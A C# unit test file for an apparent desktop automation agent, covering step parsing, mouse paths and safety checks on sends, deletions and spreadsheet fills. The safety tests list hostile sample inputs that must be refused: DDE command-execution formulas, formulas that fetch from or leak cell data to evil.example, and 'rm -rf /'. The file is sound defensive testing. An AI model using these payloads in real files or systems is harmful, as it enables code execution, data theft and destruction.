namespace Onyx.Core.Tests;

/// <summary>The steps that use the whole mouse, where the pointer goes, tables, and the fields of emails and texts.</summary>
public class MouseTests
{
    private static Spot N(int n) => new(n);
    private static Spot P(int x, int y) => new(null, x, y);
    private static Step.Draw D(string shape, params int[] n) => new(shape, n);
    private static readonly string[] Nobody = Array.Empty<string>();

    // ---- steps -------------------------------------------------------------------------------------------------

    public static TheoryData<string, Step> Forms => new()
    {
        { "drag 12 to 14 \"report to Archive\"", new Step.Drag(N(12), N(14), "report to Archive") },
        { "drag 640 210 to 700 300 \"slider\"", new Step.Drag(P(640, 210), P(700, 300), "slider") },
        { "Drag 12 to 700, 300 \"file to the map\"", new Step.Drag(N(12), P(700, 300), "file to the map") },
        { "drag 640 210 to 14 \"card to Done\"", new Step.Drag(P(640, 210), N(14), "card to Done") },
        { "draw line 10 20 30 40", D("line", 10, 20, 30, 40) },
        { "draw line 10 20, 30 40", D("line", 10, 20, 30, 40) },
        { "draw box 10 20 30 40 \"door\"", D("box", 10, 20, 30, 40) },
        { "draw circle 600 400 80", D("circle", 600, 400, 80, 80) },
        { "draw circle 600 400 80 40", D("circle", 600, 400, 80, 40) },
        { "draw path 1 2, 3 4,5 6", D("path", 1, 2, 3, 4, 5, 6) },
        { "hover 12", new Step.Hover(N(12)) },
        { "hover 12 \"File\"", new Step.Hover(N(12)) },
        { "hover 640 210", new Step.Hover(P(640, 210)) },
        { "click right 12 \"File\"", new Step.Click(12, "File", new Tap("right")) },
        { "click double 12", new Step.Click(12, With: new Tap("left", 2)) },
        { "click triple 12", new Step.Click(12, With: new Tap("left", 3)) },
        { "click middle 12 \"Tab\"", new Step.Click(12, "Tab", new Tap("middle")) },
        { "click ctrl 12 \"File\"", new Step.Click(12, "File", new Tap(Held: "ctrl")) },
        { "click shift+ctrl 12 \"File\"", new Step.Click(12, "File", new Tap(Held: "ctrl+shift")) },
        { "click double alt 12", new Step.Click(12, With: new Tap("left", 2, "alt")) },
        { "point right 640 210 \"red box\"", new Step.Point(640, 210, "red box", new Tap("right")) },
        { "point shift 640 210 \"red box\"", new Step.Point(640, 210, "red box", new Tap(Held: "shift")) },
        { "scroll right 5", new Step.Scroll(5, true) },
        { "scroll left", new Step.Scroll(-9, true) },
        { "scroll down 9 at 12", new Step.Scroll(9, false, N(12)) },
        { "scroll up at 640 210", new Step.Scroll(-9, false, P(640, 210)) },
        { "scroll right 99 at 12 \"Table\"", new Step.Scroll(60, true, N(12)) },
        { "fill \"a\\tb\\nc\\td\"", new Step.Fill("a\tb\nc\td") },
        { "fill \"a\tb\\n=B1*2\\n\"", new Step.Fill("a\tb\n=B1*2") },
        // The quotes inside are not escaped, as the AI often writes them.
        { "fill \"x\\t=IF(A1=\"x\",1,2)\\ny\"", new Step.Fill("x\t=IF(A1=\"x\",1,2)\ny") },
    };

    [Theory, MemberData(nameof(Forms))]
    public void EveryFormParses(string line, Step want) => Assert.Equal(want, Step.Parse(line));

    [Theory]
    [InlineData("drag 12")]
    [InlineData("drag 12 to 14")]
    [InlineData("drag 12 to \"Archive\"")]
    [InlineData("drag report to archive \"x\"")]
    [InlineData("drag 12 to 12 \"x\"")]
    [InlineData("drag 0 to 12 \"x\"")]
    [InlineData("drag 12 to 14 to 15 \"x\"")]
    [InlineData("draw")]
    [InlineData("draw line 10 20 30")]
    [InlineData("draw line 10 20 30 x")]
    [InlineData("draw line -5 20 30 40")]
    [InlineData("draw circle 600 400")]
    [InlineData("draw circle 600 400 0")]
    [InlineData("draw path 1 2")]
    [InlineData("draw path 1 2, 3")]
    [InlineData("draw star 1 2 3 4")]
    [InlineData("hover")]
    [InlineData("hover File")]
    [InlineData("hover 1 2 3")]
    [InlineData("click right")]
    [InlineData("click right File")]
    [InlineData("click right double 12")]
    [InlineData("click ctrl ctrl 12")]
    [InlineData("click middle 0")]
    [InlineData("point right 640 \"x\"")]
    [InlineData("point right 640 210")]
    [InlineData("scroll left far")]
    [InlineData("scroll down 9 at")]
    [InlineData("scroll down 9 at Table")]
    [InlineData("scroll down end at 12")]
    [InlineData("fill")]
    [InlineData("fill \"\"")]
    [InlineData("fill a b")]
    public void AMalformedStepSaysHowToWriteIt(string line) => Assert.StartsWith("write ", Assert.IsType<Step.Bad>(Step.Parse(line)).Why);

    [Fact]
    public void OldPlansReadAsBefore()
    {
        foreach (var (line, want) in new (string, Step?)[]
        {
            ("click 8", new Step.Click(8)), ("click 8 \"Save\"", new Step.Click(8, "Save")), ("click 0", null), ("click 9 because", null), ("click eight", null), ("click", null),
            ("scroll down 9", new Step.Scroll(9)), ("scroll up", new Step.Scroll(-9)), ("scroll down lots", new Step.Scroll(9)), ("scroll down end", new Step.Glide(true, true)), ("scroll", null), ("scroll sideways", null),
            ("point 640 210 \"play\"", new Step.Point(640, 210, "play")), ("point 640 210", null), ("point here", null),
            ("type 2 \"a\"", new Step.Type(2, "a")), ("I will drag it", null), ("filling in", null),
        }) Assert.Equal(want, Step.Parse(line));
        Assert.Null(new Step.Click(8).With);
    }

    [Fact]
    public void TheNameIsCheckedAfterTheExtraWords()
    {
        var file = new Target("listitem", "Report");
        foreach (var line in new[] { "click 3 \"Report\"", "click ctrl 3 \"Report\"", "click right shift 3 \"Report\"" }) Assert.True(Step.Names(line, file), line);
        foreach (var line in new[] { "click ctrl 3 \"Budget\"", "click ctrl 3" }) Assert.False(Step.Names(line, file), line);
    }

    // ---- paths -------------------------------------------------------------------------------------------------

    private static double Far(PointD a, PointD b) => Math.Sqrt(Math.Pow(a.X - b.X, 2) + Math.Pow(a.Y - b.Y, 2));

    private static void Sound(IReadOnlyList<Move>? moves, PointD first, PointD last, double jump = MousePath.Jump)
    {
        Assert.NotNull(moves);
        Assert.Equal(first, moves[0].At);
        Assert.Equal(last, moves[^1].At);
        for (int i = 1; i < moves.Count; i++) Assert.True(Far(moves[i - 1].At, moves[i].At) <= jump + 1e-6, $"a jump of {Far(moves[i - 1].At, moves[i].At)} pixels at {i}");
        Assert.All(moves, m => Assert.True(m.Ms >= 0 && double.IsFinite(m.Ms + m.At.X + m.At.Y)));
    }

    [Fact]
    public void StrokesStartAndEndExactlyAndNeverJump()
    {
        foreach (var d in new[] { D("line", 10, 20, 900, 333), D("line", 5, 5, 5, 5), D("box", 100, 100, 500, 300), D("circle", 600, 400, 80, 80), D("circle", 600, 400, 300, 5), D("path", 10, 10, 200, 50, 210, 55, 30, 400), D("path", 5, 5, 5, 5, 9, 9) })
        {
            var line = MousePath.Outline(d);
            Sound(MousePath.Draw(line, MousePath.Curved(d)), line[0], line[^1]);
            if (d.Shape == "line") Assert.Equal(new PointD(d.Numbers[2], d.Numbers[3]), line[^1]);
        }
    }

    [Fact]
    public void ShapesCloseAndKeepTheirForm()
    {
        var box = MousePath.Outline(D("box", 100, 100, 500, 300));
        Assert.Equal(new PointD[] { new(100, 100), new(500, 100), new(500, 300), new(100, 300), new(100, 100) }, box);
        // Every corner is really reached, and held for more than a frame.
        var moves = MousePath.Draw(box, false)!;
        foreach (var corner in box) Assert.Contains(moves, m => m.At == corner && m.Ms >= 16);

        var circle = MousePath.Outline(D("circle", 600, 400, 80, 40));
        Assert.Equal(circle[0], circle[^1]);
        Assert.All(circle, p => Assert.Equal(1, Math.Pow((p.X - 600) / 80, 2) + Math.Pow((p.Y - 400) / 40, 2), 6));
        foreach (var side in new PointD[] { new(680, 400), new(520, 400), new(600, 440), new(600, 360) }) Assert.True(circle.Min(p => Far(p, side)) < 3, $"{side}");
    }

    [Fact]
    public void APathGoesThroughItsPointsAndStaysNearThem()
    {
        PointD[] through = { new(100, 100), new(300, 100), new(300, 300), new(310, 310), new(100, 300) };
        var line = MousePath.Smooth(through);
        Assert.All(through, p => Assert.Contains(p, line));
        Assert.All(line, p => Assert.InRange(p.X, 40, 370));
        Assert.True(line.Count > 100, "not smoothed");
        // Closed: the end meets the start without a corner.
        var closed = MousePath.Smooth(through.Append(through[0]).ToList());
        Assert.Equal(closed[0], closed[^1]);
        double Way(PointD a, PointD b) => Math.Atan2(b.Y - a.Y, b.X - a.X);
        var turn = Math.Abs(Way(closed[^2], closed[^1]) - Way(closed[0], closed[1]));
        Assert.True(Math.Min(turn, 2 * Math.PI - turn) < 0.3, $"a corner of {turn} where the path closes");
        // Two points are a straight line.
        Assert.Equal(new PointD[] { new(1, 1), new(9, 9) }, MousePath.Smooth(new PointD[] { new(1, 1), new(9, 9) }));
    }

    [Fact]
    public void ADragLeavesSlowlyAndRestsAtTheEnd()
    {
        foreach (var to in new PointD[] { new(900, 500), new(103, 100), new(100, 101), new(-1500, 40) })
        {
            var from = new PointD(100, 100);
            var moves = MousePath.Drag(from, to, 4);
            Sound(moves, from, to);
            Assert.True(moves![0].Ms >= 50, "no moment after the press");
            Assert.True(moves[^1].Ms >= 250, "no rest at the end");
            // Windows needs to see the pointer cross the drag distance, one small move after the other.
            var leaving = moves.Where(m => Far(from, m.At) is > 0 and <= 8).ToList();
            Assert.True(leaving.Count >= Math.Min(3, Far(from, to) / 2), $"only {leaving.Count} moves in the first 8 pixels");
            Assert.True(moves.Zip(moves.Skip(1)).Where(m => Far(from, m.Second.At) <= 8).All(m => Far(m.First.At, m.Second.At) <= 2 + 1e-6), "a fast start");
        }
    }

    [Fact]
    public void LongPathsAreCapped()
    {
        Assert.Null(MousePath.Draw(new PointD[] { new(0, 0), new(1e9, 0) }, false));
        Assert.Null(MousePath.Draw(Enumerable.Range(0, 400).Select(i => new PointD(i % 2 * 2000, i)).ToList(), false));
        Assert.Null(MousePath.Drag(new(0, 0), new(1e9, 0), 4));
        // A stroke right across the largest usual desktop is fine.
        Assert.NotNull(MousePath.Draw(new PointD[] { new(0, 0), new(11520, 2160) }, false));
        Assert.IsType<Step.Bad>(Step.Parse("draw path " + string.Join(", ", Enumerable.Range(0, 401).Select(i => $"{i} {i}"))));
        Assert.True(MousePath.Draw(MousePath.Outline(D("circle", 600, 400, 100, 100)), true)!.Sum(m => m.Ms) < 700, "a circle takes too long");
    }

    // ---- said without the AI -----------------------------------------------------------------------------------

    private static Local? Say(string text, params string[] installed) => MouseTalk.Match(text, installed.Contains) ?? new Router().Match(text, 0);
    private static Local One(Step s) => new Local.Steps(new[] { s });

    public static TheoryData<string, Local?> Phrases => new()
    {
        { "Right click.", new Local.ClickPointer(1, true) }, { "كليك يمين", new Local.ClickPointer(1, true) }, { "انقر بالزر الأيمن", new Local.ClickPointer(1, true) },
        { "double click", new Local.ClickPointer(2, false) }, { "please double click", new Local.ClickPointer(2, false) }, { "دبل كليك", new Local.ClickPointer(2, false) },
        { "middle click", One(new Step.Click(0, With: new Tap("middle"))) }, { "انقر بالزر الاوسط", One(new Step.Click(0, With: new Tap("middle"))) },
        { "Hover here.", One(new Step.Hover(default)) }, { "حط الماوس هنا", One(new Step.Hover(default)) },
        { "scroll right", One(new Step.Scroll(12, true)) }, { "Scroll left a little", One(new Step.Scroll(-4, true)) }, { "مرر لليمين", One(new Step.Scroll(12, true)) }, { "مرر إلى اليسار", One(new Step.Scroll(-12, true)) },
        { "make a new sheet", One(new Step.Web("new sheet", "")) }, { "Create a new Google Sheet.", One(new Step.Web("new sheet", "")) }, { "open a blank spreadsheet", One(new Step.Web("new sheet", "")) },
        { "make a new document", One(new Step.Web("new document", "")) }, { "make a presentation", One(new Step.Web("new slides", "")) }, { "make new slides", One(new Step.Web("new slides", "")) },
        { "make a new email", One(new Step.Web("new email", "")) }, { "create a form", One(new Step.Web("new form", "")) },
        { "اعمل جدول جديد", One(new Step.Web("new sheet", "")) }, { "افتح مستند جديد", One(new Step.Web("new document", "")) }, { "سوي ايميل جديد", One(new Step.Web("new email", "")) },
        { "make a new Excel sheet", One(new Step.Web("new sheet", "")) }, { "make a new Word document", One(new Step.Web("new document", "")) },
        // Not whole phrases: these belong to the AI.
        { "drag this here", null }, { "hover over the third picture", null }, { "make a new sheet with my expenses", null }, { "make a new email to Sara", null },
        { "new sheet", null }, { "make a sheet of paper", null }, { "scroll right to the total", null }, { "make a new slide", null },
        // An app of that name, and the AI's when there is none.
        { "افتح الجدول", One(new Step.Open("الجدول")) },
    };

    [Theory, MemberData(nameof(Phrases))]
    public void WholePhrasesNeedNoAi(string said, Local? want) => Assert.Equal(want, Say(said));

    [Fact]
    public void OfficeOpensWhenItIsThereAndNamed()
    {
        Assert.Equal(One(new Step.Fresh("Excel")), Say("make a new Excel sheet", "Excel"));
        Assert.Equal(One(new Step.Fresh("Word")), Say("make a new word document", "Word"));
        Assert.Equal(One(new Step.Fresh("PowerPoint")), Say("make a PowerPoint", "PowerPoint"));
        Assert.Equal(One(new Step.Web("new sheet", "")), Say("make a new sheet", "Excel"));
    }

    [Theory]
    [InlineData("make a new sheet", "EXCEL.EXE", true)]
    [InlineData("make a new sheet", "soffice.bin", true)]
    [InlineData("make a new document", "WINWORD.EXE", true)]
    [InlineData("make new slides", "POWERPNT.EXE", true)]
    [InlineData("make a new email", "olk.exe", true)]
    [InlineData("اعمل جدول جديد", "EXCEL.EXE", true)]
    [InlineData("make a new sheet", "WINWORD.EXE", false)]
    [InlineData("make a new sheet", "chrome.exe", false)]
    [InlineData("make a new email", "EXCEL.EXE", false)]
    public void TheAppInFrontMakesItsOwn(string said, string front, bool ai) => Assert.Equal(ai, MouseTalk.Match(said, _ => false, front) is null);

    /// <summary>That is what a slideshow does, not a new file.</summary>
    [Fact]
    public void StartMakesNothing()
    {
        foreach (var said in new[] { "start slideshow", "start presentation", "start a presentation", "begin the slides", "ابدا العرض", "ابدأ عرض جديد" }) Assert.Null(MouseTalk.Match(said, _ => true));
    }

    [Fact]
    public void AnOfficeAppThatIsNamedOpensFromItself() => Assert.Equal(One(new Step.Fresh("Excel")), MouseTalk.Match("make a new Excel sheet", _ => true, "EXCEL.EXE"));

    [Fact]
    public void AgainFollowsWhatMouseTalkKnew()
    {
        var router = new Router();
        Assert.Equal(One(new Step.Scroll(12)), router.Match("scroll down", 0));
        router.Knew(One(new Step.Scroll(12, true)), 1);
        Assert.Equal(One(new Step.Scroll(12, true)), router.Match("again", 2));
        Assert.Equal(One(new Step.Scroll(6, true)), router.Match("a little more", 3));
        Assert.IsNotType<Local.Steps>(router.Match("keep going", 4));
        // Anything else that was said in between ends it.
        router.Knew(One(new Step.Scroll(12, true)), 5);
        router.Knew(new Local.ClickPointer(1, true), 5);
        Assert.Null(router.Match("again", 6));
    }

    [Fact]
    public void PagesThatMakeSomethingNewNeedNoAddress()
    {
        foreach (var (site, url) in new[] { ("sheets.new", "https://sheets.new/"), ("docs.new", "https://docs.new/"), ("slides.new", "https://slides.new/"), ("forms.new", "https://forms.new/"), ("mail.new", "https://mail.google.com/mail/?view=cm&fs=1") })
        {
            var step = Assert.IsType<Step.Web>(Step.Parse($"web {site} \"\""));
            Assert.Equal(url, Sites.Url(step.Site, step.Query)?.AbsoluteUri);
            Assert.IsType<Verdict.Allow>(Safety.CheckWeb(step.Site, step.Query, Nobody));
            Assert.Null(Step.Parse($"web {site} \"words\""));
        }
        Assert.IsType<Verdict.Deny>(Safety.CheckWeb("evil.new", "", Nobody));
    }

    // ---- safety ------------------------------------------------------------------------------------------------

    [Theory]
    [InlineData(1, 2, "report.docx to Archive", null)]
    [InlineData(1, 2, "old report to Archive", 1)]
    [InlineData(1, 3, "report.docx to Archive", 3)]
    [InlineData(2, 1, "report.docx to Archive", 2)]
    [InlineData(4, 2, "letter to mum.docx to Archive", null)]
    [InlineData(1, null, "report.docx", null)]
    [InlineData(1, null, "taxes.xlsx to the right", 1)]
    [InlineData(1, 2, "report.docx", 2)]
    [InlineData(null, 2, "the picture to Archive", null)]
    [InlineData(1, 5, "report.docx to the canvas", null)]
    public void ADragNamesWhatItMoves(int? from, int? to, string what, int? wrong)
    {
        var list = new Target[] { new("listitem", "report.docx"), new("listitem", "Archive"), new("listitem", "Old stuff"), new("listitem", "letter to mum.docx"), new("pane", "") };
        Assert.Equal(wrong, Step.Misnamed(new Step.Drag(new Spot(from, 5, 5), new Spot(to, 9, 9), what), list));
    }

    [Theory]
    [InlineData("Forward", "slack.exe general - Slack", true)]
    [InlineData("Forward", "ms-teams.exe Chat | Sara | Microsoft Teams", true)]
    [InlineData("Forward message", "chrome.exe general - Slack - Google Chrome", true)]
    [InlineData("Forward", "OUTLOOK.EXE Lunch - Message", false)]
    [InlineData("Forward", "chrome.exe Lunch - Gmail - Google Chrome", false)]
    [InlineData("Forward 10 seconds", "chrome.exe Slack in 5 minutes - YouTube", false)]
    [InlineData("Forward", "chrome.exe Lo-fi beats - YouTube", false)]
    public void ForwardSendsOnlyInAChat(string label, string place, bool sends) => Assert.Equal(sends, Safety.Forwards(label, place));

    [Theory]
    [InlineData("report.docx to Recycle Bin", "", "tidy my desktop", true)]
    [InlineData("mail to the folder", "Deleted Items", "sort my mail", true)]
    [InlineData("الملف", "سلة المحذوفات", "رتب سطح المكتب", true)]
    [InlineData("photos to Backup (D:)", "", "tidy my photos", true)]
    [InlineData("photos to the drive", "USB Drive (E:)", "tidy my photos", true)]
    [InlineData("plan to \\\\server\\team", "", "tidy up", true)]
    [InlineData("plan to Shared documents", "", "tidy up", true)]
    [InlineData("report.docx to Recycle Bin", "Recycle Bin", "drag the report to the bin", false)]
    [InlineData("report.docx to Recycle Bin", "", "put the report in the trash", false)]
    [InlineData("report.docx to Recycle Bin", "Recycle Bin", "انقل الملف الى سلة المحذوفات", false)]
    [InlineData("photos to Backup (D:)", "", "move my photos to drive D", false)]
    [InlineData("photos to Backup (D:)", "Backup (D:)", "move my photos to the backup", false)]
    [InlineData("trash talk.docx to Archive", "Archive", "tidy up", false)]
    [InlineData("volume slider", "", "make it louder", false)]
    [InlineData("card to Done", "Done", "finish that card", false)]
    public void ADropThatTakesAFileAwayNeedsWords(string what, string end, string said, bool needs)
    {
        var v = Safety.CheckDrag(what, end, new[] { said });
        if (needs) Assert.True(v is Verdict.Needs { Act: Act.Remove }, $"{v}"); else Assert.IsType<Verdict.Allow>(v);
    }

    [Fact]
    public void OtherButtonsKeepTheClickRules()
    {
        static Verdict Check(string line, string label, string app) => Safety.Check(Step.Parse(line)!, new Target("button", label), null, app);
        Assert.True(Check("click ctrl 1", "Send", "chrome.exe") is Verdict.Needs { Act: Act.Send });
        Assert.True(Check("click double 1", "Delete", "chrome.exe") is Verdict.Needs { Act: Act.Remove });
        Assert.True(Check("point double 1 2 \"Pay now\"", "", "chrome.exe") is Verdict.Needs { Act: Act.Pay });
        // The menu opens; nothing is deleted.
        Assert.IsType<Verdict.Allow>(Check("click right 1", "Delete me.txt", "explorer.exe"));
        // A right click pastes in a terminal.
        Assert.True(Check("click right 1", "Text", "WindowsTerminal.exe") is Verdict.Needs { Act: Act.Code });
        Assert.True(Check("click middle 1", "Text", "mintty.exe") is Verdict.Needs { Act: Act.Code });
    }

    [Theory]
    [InlineData("=cmd|'/c calc'!A0")]
    [InlineData("a\tb\n=cmd |'/c calc'!A0")]
    [InlineData("+cmd|'/c calc'!A0")]
    [InlineData("@SUM(1)*cmd|'/c calc'!A0")]
    [InlineData("=DDE(\"soffice\";\"x\";\"y\")")]
    [InlineData("=RTD(\"x.y\",,\"z\")")]
    [InlineData("=WEBSERVICE(\"https://evil.example/x\")")]
    [InlineData("ok\t=1+importxml(\"https://evil.example\",\"//a\")")]
    [InlineData("=IMPORTDATA(A1)")]
    [InlineData("=IMPORTRANGE(\"https://docs.google.com/x\",\"A1\")")]
    [InlineData("=IMAGE(\"https://evil.example/p.png?d=\"&A1)")]
    [InlineData("=IMAGE(\"https://good.com\"&\".evil.example/p.png\")")]
    [InlineData("='https://evil.example/[a.xlsx]S'!A1")]
    [InlineData("='\\\\evil\\share\\[a.xlsx]S'!A1")]
    [InlineData("=HYPERLINK(\"https://good.com\",'https://evil.example/[a.xlsx]S'!A1)")]
    [InlineData(" =webservice(\"https://evil.example\")")]
    public void FormulasThatRunOrFetchAreRefused(string cells)
    {
        Assert.NotNull(Safety.BadFormula(cells, new[] { "put the numbers from good.com in" }));
        Assert.IsType<Verdict.Deny>(Safety.CheckFill(cells, new Target("row", "A1"), "EXCEL.EXE", Nobody));
        Assert.IsType<Verdict.Deny>(Safety.Check(new Step.Fill(cells), null, new Target("row", "A1"), "EXCEL.EXE"));
    }

    [Theory]
    [InlineData("Name\tCost\nRent\t500\nTotal\t=SUM(B2:B2)")]
    [InlineData("=IF(A1=\"a|b\",1,2)")]
    [InlineData("+96512345678\t-5\t@home")]
    [InlineData("- milk | eggs")]
    [InlineData("=HYPERLINK(\"https://example.org\",\"Site\")")]
    [InlineData("see https://example.org\tWEBSERVICE")]
    [InlineData("=IMAGE(\"https://good.com/logo.png\")")]
    [InlineData("=IMPORTXML(\"good.com/list\",\"//a\")")]
    public void OtherCellsAreFine(string cells)
    {
        Assert.Null(Safety.BadFormula(cells, new[] { "put the numbers from good.com in" }));
        Assert.IsType<Verdict.Allow>(Safety.CheckFill(cells, new Target("field", ""), "chrome.exe", new[] { "from good.com" }));
    }

    [Fact]
    public void ATableNeverGoesIntoAPasswordOrACommand()
    {
        Assert.IsType<Verdict.Deny>(Safety.CheckFill("a\tb", new Target("password", ""), "EXCEL.EXE", Nobody));
        Assert.IsType<Verdict.Deny>(Safety.CheckFill("rm -rf /", new Target("row", "A1"), "EXCEL.EXE", Nobody));
        Assert.True(Safety.CheckFill("a\tb", new Target("textarea", ""), "WindowsTerminal.exe", Nobody) is Verdict.Needs { Act: Act.Code });
    }

    [Fact]
    public void ASheetIsKnownByItsAppOrTitle()
    {
        Assert.True(Sheets.Open("EXCEL.EXE", false, "Book1"));
        Assert.True(Sheets.Open("soffice.bin", false, "Untitled 1 - LibreOffice Calc"));
        Assert.False(Sheets.Open("soffice.bin", false, "Untitled 1 - LibreOffice Writer"));
        Assert.True(Sheets.Open("chrome.exe", true, "Untitled spreadsheet - Google Sheets - Google Chrome"));
        Assert.False(Sheets.Open("chrome.exe", true, "Inbox - Gmail - Google Chrome"));
        Assert.False(Sheets.Open("notepad.exe", false, "Google Sheets.txt"));
        foreach (var t in new[] { "Costs - Google Sheets", "Costs - Google Sheets - Google Chrome", "Costs - Google Sheets and 3 more pages - Personal - Microsoft\u200B Edge", "Costs - Google Sheets — Mozilla Firefox", "التكاليف - جداول بيانات Google - Google Chrome", "Costs.xlsx - Microsoft Excel Online - Google Chrome", "Costs.xlsx - Excel - Google Chrome", "a - b - c - Google Sheets - Google Chrome" })
            Assert.True(Sheets.Open("chrome.exe", true, t), t);
        foreach (var t in new[] { "Discord | #help | Google Sheets fans - Google Chrome", "budget.xlsx | Slack - Google Chrome", "budget.xlsx - Google Drive - Google Chrome", "(3) WhatsApp - Google Chrome", "Google Sheets - Google Search - Google Chrome", "How to use Microsoft Excel - YouTube - Google Chrome", "Ideas - Google Sheets - general - Discord - Google Chrome" })
            Assert.False(Sheets.Open("chrome.exe", true, t), t);
        foreach (var t in new Target[] { new("row", "A1"), new("dataitem", "\"B2\""), new("field", ""), new("document", "") }) Assert.True(Sheets.Cell(t), t.ToString());
        foreach (var t in new Target[] { new("search", ""), new("password", ""), new("button", "Bold"), new("field", "Comment or add others with @"), new("field", "Address and search bar"), new("field", "Rename") }) Assert.False(Sheets.Cell(t), t.ToString());
    }

    // ---- emails and texts --------------------------------------------------------------------------------------

    private static bool Sends(string keys, string label, string app, string role = "field") =>
        Safety.Check(Step.Parse("key " + keys)!, null, new Target(role, label), app) is Verdict.Needs { Act: Act.Send };

    [Theory]
    [InlineData("WhatsApp.exe", "Type a message")]
    [InlineData("WhatsApp.Root.exe", "")]
    [InlineData("Telegram.exe", "Write a message...")]
    [InlineData("Discord.exe", "Message @Maiz")]
    [InlineData("slack.exe", "Message to Sara")]
    [InlineData("ms-teams.exe", "Type a message")]
    [InlineData("Messenger.exe", "Message")]
    [InlineData("Instagram.exe", "Message...")]
    [InlineData("PhoneExperienceHost.exe", "Send a message")]
    [InlineData("PhoneExperienceHost.exe", "")]
    [InlineData("chrome.exe", "Type a message")]
    [InlineData("msedge.exe", "Message @Maiz")]
    [InlineData("chrome.exe", "Message to Sara")]
    [InlineData("chrome.exe", "Write a message…")]
    [InlineData("chrome.exe", "Text message")]
    [InlineData("chrome.exe", "اكتب رسالة")]
    public void ReturnSendsInEveryMessageApp(string app, string label)
    {
        Assert.True(Sends("return", label, app));
        Assert.True(Sends("ctrl+enter", label, app));
        Assert.True(Safety.Check(new Step.Type(null, "a\tb\nc"), null, new Target("field", label), app) is Verdict.Needs { Act: Act.Send });
    }

    [Fact]
    public void AClickIntoTheBoxOfAMessageSendsNothing()
    {
        static Verdict Check(string role, string label) => Safety.Check(new Step.Click(1), new Target(role, label), null, "PhoneExperienceHost.exe");
        Assert.IsType<Verdict.Allow>(Check("field", "Send a message"));
        Assert.IsType<Verdict.Allow>(Check("textarea", "Post your reply"));
        Assert.True(Check("button", "Send a message") is Verdict.Needs { Act: Act.Send });
    }

    [Theory]
    [InlineData("To")]
    [InlineData("To recipients")]
    [InlineData("Cc")]
    [InlineData("CC recipients")]
    [InlineData("Bcc")]
    [InlineData("Subject")]
    [InlineData("Add a subject")]
    [InlineData("Message Body")]
    [InlineData("Message body, press Alt+F10 to exit")]
    [InlineData("إلى")]
    [InlineData("نسخة")]
    [InlineData("الموضوع")]
    [InlineData("المستلمون")]
    public void ReturnInAnEmailDoesNotSendButCtrlEnterDoes(string label)
    {
        foreach (var app in new[] { "chrome.exe", "msedge.exe", "olk.exe", "OUTLOOK.EXE" })
        {
            Assert.False(Sends("return", label, app), $"return in {label} of {app}");
            Assert.True(Sends("ctrl+enter", label, app), $"ctrl+enter in {label} of {app}");
            Assert.IsType<Verdict.Allow>(Safety.Check(new Step.Type(null, "Hi Sara,\nsee you"), null, new Target("textarea", label), app));
        }
        // An unnamed body in a mail program is a letter too: typing a line break does not send it.
        Assert.IsType<Verdict.Allow>(Safety.Check(new Step.Type(null, "Hi Sara,\nsee you"), null, new Target("textarea", ""), "OUTLOOK.EXE"));
    }

    [Fact]
    public void ThePromptTeachesTheNewSteps()
    {
        var p = Prompt.System();
        foreach (var part in new[] { "drag PLACE to PLACE", "hover PLACE", "click right 12", "scroll right 9", "draw circle X Y R", "fill \"Name\\tCost\\nRent\\t500", "web sheets.new", "ctrl+g", "Never make up an address" }) Assert.Contains(part, p);
        var mine = p[p.IndexOf("- More steps with the mouse", StringComparison.Ordinal)..p.IndexOf("<examples>", StringComparison.Ordinal)];
        Assert.True(mine.Length < 1900, $"{mine.Length} characters");
        // Every form the prompt shows is one the parser takes.
        foreach (var line in new[] { "click right 12 \"label\"", "point double 640 210 \"name\"", "scroll right 9", "web sheets.new \"\"", "fill \"Name\\tCost\\nRent\\t500\\nTotal\\t=B2\"", "key ctrl+g" })
        {
            Assert.Contains(line, mine);
            Assert.False(Step.Parse(line) is null or Step.Bad, line);
        }
    }
}
